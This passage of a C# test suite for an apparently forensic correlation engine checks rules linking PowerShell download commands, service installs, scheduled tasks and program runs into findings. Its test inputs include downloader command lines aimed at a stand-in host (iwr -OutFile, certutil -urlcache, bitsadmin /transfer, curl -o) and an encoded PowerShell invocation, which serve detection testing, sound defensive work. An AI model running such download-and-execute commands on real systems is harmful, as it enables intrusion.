        Assert.DoesNotContain("c.ps1", f.Fields["evidence"]);
    }

    // ---- JoinKeys.CommandTarget adversarial -----------------------------------------------------------

    [Theory]
    [InlineData("iwr http://u/x -OutFile \"\"")]
    [InlineData("iwr http://u/x -OutFile")]
    [InlineData("curl -o")]
    [InlineData("certutil -urlcache")]
    [InlineData("certutil -urlcache -f http://u/x")]
    [InlineData("bitsadmin /transfer j http://u/x")]
    [InlineData("\"\"\"\"\"\"")]
    [InlineData("-OutFile -OutFile -OutFile")]
    public void Command_target_malformed_commands_give_no_key_and_no_exception(string cmd) => Assert.Null(JoinKeys.CommandTarget(cmd));

    [Fact]
    public void Command_target_an_unterminated_quote_reads_to_the_end_of_the_text()
    {
        Assert.Equal("/t/unterminated.exe", JoinKeys.CommandTarget("iwr http://u/x -OutFile \"C:\\t\\unterminated.exe"));
    }

    [Fact]
    public void Command_target_resolves_dot_dot_segments_so_a_traversal_destination_still_links()
    {
        Assert.Equal("/windows/a.exe", JoinKeys.CommandTarget("iwr http://u/x -OutFile C:\\Users\\raj\\..\\..\\Windows\\a.exe"));
    }

    [Fact]
    public void Command_target_handles_unicode_unc_and_control_characters_without_throwing()
    {
        Assert.Equal("/用户/файл.exe", JoinKeys.CommandTarget("iwr http://u/x -OutFile \"C:\\用户\\файл.exe\""));
        Assert.NotNull(JoinKeys.CommandTarget("iwr http://u/x -OutFile \\\\srv\\share\\a.exe"));
        _ = JoinKeys.CommandTarget("iwr http://u/x -OutFile \"C:\\t\\a\0b.exe\"");
        Assert.Null(JoinKeys.CommandTarget("iwr http://u/x -OutFile C:\\t\\" + new string('d', 2000) + ".exe"));
    }

    [Fact]
    public void Command_target_unc_destination_links_to_a_run_of_the_same_share_path()
    {
        const string unc = @"\\srv\share\a.exe";
        Assert.Equal(Severity.Medium, One(new[] { Cmd4104($"iwr http://u/x -OutFile {unc}"), Bam(Sid, T(3), unc) }, "COR-DLRUN-01").Severity);
    }

    [Fact]
    public void Command_target_pathological_inputs_finish_in_bounded_time()
    {
        var cases = new[]
        {
            new string('"', 1_000_000), new string('\'', 1_000_000), string.Concat(Enumerable.Repeat("curl -o ", 200_000)),
            string.Concat(Enumerable.Repeat("(,;", 300_000)) + "-OutFile C:\\a\\b.exe", new string(' ', 1_000_000) + "-OutFile C:\\a\\b.exe",
            "-OutFile " + new string('x', 5_000_000), string.Concat(Enumerable.Repeat("\"a ", 400_000)), new string('\u0000', 500_000),
        };
        var sw = System.Diagnostics.Stopwatch.StartNew();
        foreach (var c in cases) _ = JoinKeys.CommandTarget(c);
        Assert.True(sw.ElapsedMilliseconds < 3000, $"took {sw.ElapsedMilliseconds} ms");
    }

    [Fact]
    public void Command_target_reads_a_destination_at_the_end_of_a_long_script()
    {
        Assert.Equal("/t/tail.exe", JoinKeys.CommandTarget(new string('x', 20_000) + "\n iwr http://u/x -OutFile C:\\t\\tail.exe"));
    }

    [Fact]
    public void Command_target_a_destination_buried_mid_script_gives_no_key_or_the_right_one_never_a_wrong_one()
    {
        var k = JoinKeys.CommandTarget(new string('x', 20_000) + "\n iwr http://u/x -OutFile C:\\t\\mid.exe\n" + new string('y', 20_000));
        Assert.True(k is null || k == "/t/mid.exe");
    }

    [Fact]
    public void Command_target_the_first_download_form_wins()
    {
        Assert.Equal("/t/first.exe", JoinKeys.CommandTarget("iwr http://u/x -OutFile C:\\t\\first.exe; iwr http://u/y -OutFile C:\\t\\second.exe"));
    }

    [Fact]
    public void Command_target_dash_o_needs_curl_in_the_command()
    {
        Assert.Null(JoinKeys.CommandTarget("tar -o C:\\t\\a.exe"));
        Assert.Equal("/t/a.exe", JoinKeys.CommandTarget("C:\\Windows\\System32\\curl.exe -o C:\\t\\a.exe http://u/x"));
    }

    // ---- COR-SVCUSER-01 -----------------------------------------------------------------------------

    [Fact]
    public void Svc_positive_checks_severity_links_and_completeness()
    {
        var f = One(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), SvcExe) }, "COR-SVCUSER-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("2 of 3 steps (1 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "record" }, Links(f));
        Assert.Equal(new[] { "Service installed", "Program ran" }, StepNames(f));
    }

    [Theory]
    [InlineData("Unsigned", true)]
    [InlineData("Untrusted", true)]
    [InlineData("Trusted", false)]
    public void Svc_unsigned_step_is_optional_and_only_for_a_not_trusted_amcache_row(string sig, bool present)
    {
        var f = One(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), SvcExe), Amc(SvcExe, Sha, 3, sig) }, "COR-SVCUSER-01");
        Assert.Equal(present, StepNames(f).Contains("Unsigned or downloaded"));
        Assert.Equal(present ? "3 of 3 steps (1 optional)" : "2 of 3 steps (1 optional)", f.Fields["completeness"]);
    }

    [Fact]
    public void Svc_a_download_dated_after_the_run_fills_the_optional_step()
    {
        var f = One(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), SvcExe), Dl(SvcExe, 3) }, "COR-SVCUSER-01");
        Assert.Contains("Unsigned or downloaded", StepNames(f));
    }

    [Fact]
    public void Svc_download_of_the_same_file_made_before_the_install_fills_the_optional_step()
    {
        var f = One(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), SvcExe), Dl(SvcExe, -30) }, "COR-SVCUSER-01");
        Assert.Contains("Unsigned or downloaded", StepNames(f));
        Assert.Equal("Downloads", Steps(f)[2].GetProperty("sub_artifact").GetString());
    }

    [Fact]
    public void Svc_event_4697_and_a_quoted_command_line_both_fire()
    {
        Assert.Single(Findings(Run(new List<Fact> { Svc(@"C:\ProgramData\Vendor\svc.exe", 0, "4697"), Bam(Sid, T(2), @"C:\ProgramData\Vendor\svc.exe") }), "COR-SVCUSER-01"));
        var quoted = Evt("Service Installs", "7045", T(0), ("data_ImagePath", "\"C:\\Users\\Public\\svc.exe\" -k run"), ("data_ServiceName", "H"));
        Assert.Single(Findings(Run(new List<Fact> { quoted, Bam(Sid, T(2), SvcExe) }), "COR-SVCUSER-01"));
    }

    [Theory]
    [InlineData(@"C:\Program Files\Neutral\svc.exe")]
    [InlineData(@"C:\Program Files (x86)\Neutral\svc.exe")]
    [InlineData(@"C:\Windows\System32\svc.exe")]
    [InlineData(@"C:\ProgramData\Microsoft\Windows Defender\svc.exe")]
    public void Svc_stock_locations_are_no_finding(string exe) =>
        None(new[] { Svc(exe, 0), Bam(Sid, T(2), exe) }, "COR-SVCUSER-01");

    [Fact]
    public void Svc_run_before_install_or_no_run_at_all_is_no_finding()
    {
        None(new[] { Svc(SvcExe, 5), Bam(Sid, T(0), SvcExe) }, "COR-SVCUSER-01");
        None(new[] { Svc(SvcExe, 0) }, "COR-SVCUSER-01");
    }

    [Fact]
    public void Svc_run_of_another_file_or_folder_is_no_finding()
    {
        None(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), @"C:\Users\Public\other.exe") }, "COR-SVCUSER-01");
        None(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), @"C:\Users\raj\Documents\svc.exe") }, "COR-SVCUSER-01");
    }

    [Fact]
    public void Svc_run_needs_a_dated_exec_row()
    {
        None(new[] { Svc(SvcExe, 0), Proc("5", SvcExe) }, "COR-SVCUSER-01");
    }

    [Fact]
    public void Svc_noise_marked_service_row_is_no_anchor()
    {
        None(new[] { Stamp(Svc(SvcExe, 0)), Bam(Sid, T(2), SvcExe) }, "COR-SVCUSER-01");
    }

    [Fact]
    public void Svc_a_run_key_in_the_same_folder_is_not_a_service()
    {
        None(new[] { RunKey(SvcExe), Bam(Sid, T(2), SvcExe) }, "COR-SVCUSER-01");
    }

    [Fact]
    public void Svc_the_same_account_running_something_else_never_links()
    {
        None(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), @"C:\Users\Public\unrelated.exe"), Bam(Sid, T(3), @"C:\Users\raj\Desktop\also_unrelated.exe") }, "COR-SVCUSER-01");
    }

    // ---- COR-TASKUSER-01 ----------------------------------------------------------------------------

    [Fact]
    public void Task_positive_checks_severity_links_and_completeness()
    {
        var f = One(new[] { TaskRow("Unsigned"), Bam(Sid, T(4), TaskExe) }, "COR-TASKUSER-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("2 of 4 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "record" }, Links(f));
        Assert.Equal(new[] { "Task set to run from user folder", "Program ran" }, StepNames(f));
    }

    [Fact]
    public void Task_running_now_and_connected_hop_from_the_path_to_the_pid()
    {
        var f = One(new[] { TaskRow("Unsigned"), Evt("Task Events", "200", T(4), ("data_ActionName", TaskExe), ("data_TaskName", "Upd")), Proc("808", TaskExe), Net("808") }, "COR-TASKUSER-01");
        Assert.Equal("4 of 4 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "record", "record", "record" }, Links(f));
        Assert.Equal("Pid", Steps(f)[3].GetProperty("join_key").GetString());
        Assert.Equal("Task Events", Steps(f)[1].GetProperty("sub_artifact").GetString());
    }

    [Fact]
    public void Task_connection_of_another_pid_leaves_the_connected_step_out()
    {
        var f = One(new[] { TaskRow("Unsigned"), Bam(Sid, T(4), TaskExe), Proc("808", TaskExe), Net("909") }, "COR-TASKUSER-01");
        Assert.Equal("3 of 4 steps (2 optional)", f.Fields["completeness"]);
    }

    [Fact]
    public void Task_a_live_process_can_stand_in_for_the_run()
    {
        Assert.Equal("2 of 4 steps (2 optional)", One(new[] { TaskRow("Unsigned"), Proc("808", TaskExe) }, "COR-TASKUSER-01").Fields["completeness"]);
    }

    [Fact]
    public void Task_registered_without_a_date_still_anchors()
    {
        var undated = Art("Scheduled Tasks", ("task_name", "Upd"), ("executable", TaskExe), ("exec_command", TaskExe), ("signature_status", "Unsigned"));
        Assert.Single(Findings(Run(new[] { undated, Bam(Sid, T(4), TaskExe) }), "COR-TASKUSER-01"));
    }

    [Theory]
    [InlineData("Trusted", false)]
    [InlineData("NotApplicable", false)]
    [InlineData("Unsigned", true)]
    [InlineData("Untrusted", true)]
    public void Task_guard_trusted_per_user_updater_is_no_finding(string sig, bool fires) =>
        Assert.Equal(fires ? 1 : 0, Findings(Run(new[] { TaskRow(sig), Bam(Sid, T(4), TaskExe) }), "COR-TASKUSER-01").Count);

    [Fact]
    public void Task_guard_a_trusted_task_with_a_command_signal_still_fires()
    {
        var f = TaskRow("Trusted", cmd: TaskExe + " powershell -enc AAAA");
        Assert.Single(Findings(Run(new[] { f, Bam(Sid, T(4), TaskExe) }), "COR-TASKUSER-01"));
    }

    [Fact]
    public void Task_in_a_stock_folder_is_no_finding_even_when_unsigned()
    {
        const string exe = @"C:\Program Files\Neutral\upd.exe";
        None(new[] { TaskRow("Unsigned", exe), Bam(Sid, T(4), exe) }, "COR-TASKUSER-01");
    }

    [Fact]
    public void Task_events_106_alone_is_not_an_anchor()
    {
        var ev = Evt("Task Events", "106", T(0), ("data_TaskName", @"\Upd"), ("data_UserContext", "raj"));
        None(new[] { ev, Bam(Sid, T(4), TaskExe) }, "COR-TASKUSER-01");
    }

    [Fact]
    public void Task_run_of_another_file_or_folder_is_no_finding()
    {
        None(new[] { TaskRow("Unsigned"), Bam(Sid, T(4), @"C:\Users\raj\AppData\Roaming\x\other.exe") }, "COR-TASKUSER-01");
        None(new[] { TaskRow("Unsigned"), Bam(Sid, T(4), @"C:\Users\raj\Desktop\upd.exe") }, "COR-TASKUSER-01");
    }

    [Fact]
    public void Task_noise_marked_task_is_no_anchor()
    {
        None(new[] { Stamp(TaskRow("Unsigned")), Bam(Sid, T(4), TaskExe) }, "COR-TASKUSER-01");
    }

    [Fact]
    public void Task_the_same_account_running_something_else_never_links()
    {
        None(new[] { TaskRow("Unsigned"), Bam(Sid, T(4), @"C:\Users\raj\AppData\Roaming\y\unrelated.exe") }, "COR-TASKUSER-01");
    }

    // ---- coverage -----------------------------------------------------------------------------------

    [Fact]
    public void Coverage_reports_evaluated_no_match_for_all_five_when_sources_ran_and_nothing_matched()
    {
        var facts = new List<Fact> { Dl(@"C:\Users\raj\Downloads\n.exe", 0), Bam(Sid, T(1), @"C:\Users\raj\Downloads\n.exe"), Amc(@"C:\Users\raj\Downloads\n.exe", Sha, 2), RunKey(@"C:\Users\raj\Downloads\n.exe") };
        var all = Run(facts);
        foreach (var id in B3Rules)
        {
            var r = Rule(all, id);
            Assert.StartsWith("evaluated", r.GetProperty("status").GetString());
            Assert.Equal(0, r.GetProperty("found").GetInt32());
        }
    }

    [Fact]
    public void Coverage_reports_source_present_zero_rows_when_the_module_ran_but_the_artifact_has_no_rows()
    {
        var facts = new List<Fact> { Art("Shimcache", ("path", @"C:\x\n.exe"), ("last_modified_utc", T(0))), Mod("crossplatform.browser", "Browsing History", ("url", "https://example.test/"), ("visit_time_utc", T(0))) };
        var all = Run(facts);
        foreach (var id in B3Rules) Assert.StartsWith("source present, 0 rows", Rule(all, id).GetProperty("status").GetString());
    }

    [Fact]
    public void Coverage_reports_not_evaluable_when_no_source_module_ran()
    {
        var all = Run(new[] { Mod("crossplatform.osmetrics", "User Accounts", ("sid", Sid), ("username", "raj")) });
        foreach (var id in B3Rules) Assert.StartsWith("not evaluable", Rule(all, id).GetProperty("status").GetString());
    }

    [Fact]
    public void Coverage_counts_a_fired_rule()
    {
        var r = Rule(Run(new[] { Svc(SvcExe, 0), Bam(Sid, T(2), SvcExe) }), "COR-SVCUSER-01");
        Assert.Equal(1, r.GetProperty("found").GetInt32());
        Assert.Equal("evaluated, 1 found", r.GetProperty("status").GetString());
    }

    [Fact]
    public void The_footprint_discloses_how_many_download_destinations_were_read()
    {
        var fp = new FootprintLog();
        Run(new[] { Cmd4104(Iwr), Cmd4104("iwr http://u/x -OutFile $v") }, fp);
        Assert.Contains(fp.Snapshot(), e => e.ModuleId == Corr && e.Detail.StartsWith("Correlation download targets: 1 command"));
    }

    // ---- keep-cited ---------------------------------------------------------------------------------

    [Fact]
    public void Cited_rows_carry_finding_refs_and_survive_noise_drop_and_the_report_budget()
    {
        var facts = DropperChain();
        facts[1] = Stamp(facts[1]); facts[3] = Stamp(facts[3]);
        var all = Run(facts);
        var f = Assert.Single(Findings(all, "COR-DROPPER-01"));
        var cited = all.Where(x => x.ModuleId != Corr && ReportBudget.IsCited(x)).ToList();
        Assert.Equal(5, cited.Count);
        Assert.All(cited, c => Assert.Contains(f.Fields["finding_id"]!, c.Fields["finding_refs"]!));
        var kept = ScanRunner.DropSystemNoise(all.ToList(), new FootprintLog());
        Assert.Equal(5, kept.Count(x => x.ModuleId != Corr && ReportBudget.IsCited(x)));
        var padded = kept.Concat(Enumerable.Range(0, 8).Select(i => Art("Amcache", ("path", $@"C:\Users\raj\Downloads\filler_{i}.exe")))).ToList();
        var (carried, _) = ReportBudget.Apply(padded, perSubArtifactCap: 2);
        Assert.Equal(5, carried.Count(x => x.ModuleId != Corr && ReportBudget.IsCited(x)));
    }

    [Fact]
    public void A_noise_stamped_run_row_cited_by_the_service_rule_survives_the_drop()
    {
        var all = Run(new[] { Svc(SvcExe, 0), Stamp(Bam(Sid, T(2), SvcExe)) });
        var f = Assert.Single(Findings(all, "COR-SVCUSER-01"));
        var kept = ScanRunner.DropSystemNoise(all.ToList(), new FootprintLog());
        Assert.Contains(kept, x => x.SubArtifact == "BAM/DAM" && x.Fields["finding_refs"]!.Contains(f.Fields["finding_id"]!));
    }

    // ---- standing: banned words, determinism, playbooks off ------------------------------------------

    private static readonly string[] Banned =
        { "suggests", "indicates", "consistent with", "supports", "malicious", "suspect", "possessed", "exfiltrated", "deliberately", "because", "in order to" };

    private static List<Fact> B3Scenario()
    {
        var f = new List<Fact> { TimeZone("UTC+05:30"), UserAccount(Sid, "raj") };
        f.AddRange(DropperChain());
        f.Add(Proc("4242", Copy)); f.Add(Net("4242"));
        f.AddRange(RatChain());
        f.Add(Cmd4104(Iwr, 20)); f.Add(Flag(Iwr, Severity.High)); f.Add(Bam(Sid, T(23), Dest)); f.Add(RunKey(Dest));
        f.Add(Svc(SvcExe, 30)); f.Add(Bam(Sid, T(32), SvcExe)); f.Add(Amc(SvcExe, new string('c', 40), 33));
        f.Add(TaskRow("Unsigned")); f.Add(Evt("Task Events", "200", T(40), ("data_ActionName", TaskExe), ("data_TaskName", "Upd"))); f.Add(Proc("808", TaskExe)); f.Add(Net("808"));
        return f;
    }

    [Fact]
    public void The_combined_scenario_fires_all_five_rules_once_and_only_dlrun_is_high()
    {
        var all = Run(B3Scenario());
        foreach (var id in B3Rules) Assert.Single(Findings(all, id));
        Assert.Equal(Severity.High, Findings(all, "COR-DLRUN-01")[0].Severity);
        foreach (var r in B3Rules.Where(r => r != "COR-DLRUN-01")) Assert.Equal(Severity.Medium, Findings(all, r)[0].Severity);
        Assert.DoesNotContain(Findings(all), f => f.Severity > Severity.High);
    }

    [Fact]
    public void No_new_title_step_name_explanation_or_finding_text_contains_a_banned_word()
    {
        var fp = new FootprintLog();
        var all = Run(B3Scenario(), fp);
        var strings = new List<string>();
        foreach (var pb in CorrelationTable.Playbooks.Where(p => B3Rules.Contains(p.Id))) { strings.Add(pb.Name); strings.AddRange(pb.OtherExplanations); strings.AddRange(pb.Steps.Select(s => s.Name)); }
        foreach (var f in Findings(all).Where(x => B3Rules.Contains(x.Fields["rule_id"]!))) strings.AddRange(new[] { f.Fields["title"], f.Fields["evidence"], f.Fields["completeness"], f.Fields["other_explanations"], f.Fields["label"] }.Select(s => s ?? ""));
        strings.AddRange(fp.Snapshot().Where(e => e.ModuleId == Corr).Select(e => e.Detail));
        Assert.True(strings.Count > 30);
        foreach (var s in strings) foreach (var w in Banned) Assert.False(s.Contains(w, StringComparison.OrdinalIgnoreCase), $"banned word '{w}' in: {s}");
    }

    [Fact]
    public void Every_new_playbook_has_an_other_explanation_and_ids_are_unique()
    {
        var pbs = CorrelationTable.Playbooks.Where(p => B3Rules.Contains(p.Id)).ToList();
        Assert.Equal(5, pbs.Count);
        Assert.All(pbs, p => Assert.NotEmpty(p.OtherExplanations));
        Assert.Equal(CorrelationTable.Playbooks.Length, CorrelationTable.Playbooks.Select(p => p.Id).Distinct().Count());
    }

    [Theory]
    [InlineData(1)]
    [InlineData(2)]
    [InlineData(3)]
    [InlineData(5)]
    [InlineData(8)]
    [InlineData(13)]
    public void Shuffled_input_gives_byte_identical_output_and_refs(int seed)
    {
        var baseline = Run(B3Scenario());
        var shuffled = Run(Shuffled(B3Scenario(), seed));
        Assert.Equal(Dump(baseline), Dump(shuffled));
        Assert.Equal(RefsDump(baseline), RefsDump(shuffled));
    }

    [Fact]
    public void Playbooks_off_emits_none_of_the_new_rules_and_a_download_still_surfaces_generically()
    {
        var off = Run(B3Scenario().Concat(DropChain("drop_off.exe")), new FootprintLog(), "/nonexistent-sidecar", playbooksOff: true);
        foreach (var id in B3Rules) Assert.Empty(Findings(off, id));
        Assert.NotEmpty(Findings(off, "COR-CHAIN-01"));
    }
}
